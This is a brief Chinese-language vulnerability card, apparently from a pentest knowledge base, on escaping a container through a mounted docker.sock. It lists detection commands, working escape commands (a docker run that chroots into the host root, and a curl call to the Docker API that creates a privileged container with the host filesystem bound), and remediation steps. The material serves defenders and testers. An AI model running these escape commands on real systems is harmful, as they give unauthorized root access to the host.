---
title: [容器] docker.sock 挂载逃逸
cve: -
severity: critical
cvss: 9.9
product: Docker / containerd（容器内挂载了 socket）
verified: false
sources: 公开资料整理（厂商公告 / 公开分析）
---

## 一句话
容器内挂了 `/var/run/docker.sock`，等于把宿主机 root 权限交给容器。

## 检测
```bash
ls -l /var/run/docker.sock
docker ps                    # 如果能跑，就是确认
```

## 逃逸
```bash
# 起一个挂宿主机根目录的容器
docker run -it --rm -v /:/host alpine chroot /host sh
```

或用 API 直接调：
```bash
curl --unix-socket /var/run/docker.sock -X POST \
  "http://localhost/containers/create" \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["/bin/sh"],"Binds":["/:/host"],"Privileged":true}'
```

## 修复
```
不要挂 docker.sock
必须用的话：用 docker-socket-proxy 做 API 白名单
或改用 rootless docker
```
